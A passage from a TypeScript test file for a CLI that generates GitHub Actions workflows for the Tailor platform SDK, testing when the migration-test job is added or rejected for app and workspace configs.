        name: "a defineApp() config",
        kind: "app-config",
        source: `{ name: "shop", db: { "main-db": ${MIGRATED_DB} } }`,
      },
      {
        name: "a defineWorkspace() config whose only application lists every namespace with migrations",
        kind: "workspace-config",
        source: `{
          db: { "main-db": ${MIGRATED_DB}, "cache-db": { files: [] } },
          apps: { shop: { db: ["main-db"] } },
        }`,
      },
    ] as const)("adds the migration test job for $name", async ({ kind, source }) => {
      const dir = nextAppDir();
      writeWorkspaceConfig(dir, kind, source);

      await setupTarget(
        baseOptions({ ...configLoaders, migrationTest: true, workspaceName: "shop", dir }),
      );

      const wf = parseYAML(
        fs.readFileSync(path.join(testDir, ".github/workflows/tailor-shop.yml"), "utf-8"),
      ) as Workflow;
      expect(wf.jobs["tailor-migration-test"]).toBeDefined();
      expect(readLock(testDir)?.targets[0]).toMatchObject({ inputs: { migrationTest: true } });
    });

    test.each([
      {
        name: "deploys several applications",
        source: `{
          db: { "main-db": ${MIGRATED_DB} },
          apps: { shop: { db: ["main-db"] }, admin: { db: ["main-db"] } },
        }`,
        message:
          "The --migration-test job copies the data of one application, but the workspace config deploys 2 applications. " +
          "Pass --migration-test-data seed, or generate the target without --migration-test.",
      },
      {
        name: "has an application that does not list a namespace with migrations",
        source: `{
          db: { "main-db": { files: [] }, "ledger-db": ${MIGRATED_DB} },
          apps: { shop: { db: ["main-db"] } },
        }`,
        message:
          "The --migration-test job copies the data of application shop, which does not list ledger-db. " +
          "Pass --migration-test-data seed, or generate the target without --migration-test.",
      },
    ])(
      "accepts --migration-test only with seed data for a workspace config that $name",
      async ({ source, message }) => {
        const dir = nextAppDir();
        writeWorkspaceConfig(dir, "workspace-config", source);

        await expect(
          setupTarget(
            baseOptions({ ...configLoaders, migrationTest: true, workspaceName: "shop", dir }),
          ),
        ).rejects.toThrow(message);
        expect(fs.existsSync(path.join(testDir, ".github/tailor.lock"))).toBe(false);

        await setupTarget(
          baseOptions({
            ...configLoaders,
            loadSeedSettings: async () => ({ datasets: {}, dataDir: testDir }),
            migrationTest: true,
            migrationTestData: "seed",
            workspaceName: "shop",
            dir,
          }),
        );
        expect(readLock(testDir)?.targets[0]?.inputs.migrationTestData).toBe("seed");
      },
    );

    test("rejects a workspace config deployed together with another --dir", async () => {
      fs.writeFileSync(
        path.join(testDir, "package.json"),
        JSON.stringify({ private: true, devDependencies: { "@tailor-platform/sdk": "1.0.0" } }),
      );
      const dir = nextAppDir();
      writeWorkspaceConfig(dir, "workspace-config", TWO_APPS);
      const legacyDir = nextAppDir();
      fs.mkdirSync(path.join(testDir, legacyDir), { recursive: true });
      fs.writeFileSync(
        path.join(testDir, legacyDir, "tailor.config.ts"),
        `import { defineConfig } from "@tailor-platform/sdk";\nexport default defineConfig({ name: "legacy" });\n`,
      );

      await expect(
        setupTarget(
          baseOptions({ ...configLoaders, workspaceName: "shop", dir: [dir, legacyDir] }),
        ),
      ).rejects.toThrow(new RegExp(`${dir}.*only --dir`, "s"));
      expect(fs.existsSync(path.join(testDir, ".github/tailor.lock"))).toBe(false);
    });
  });
});
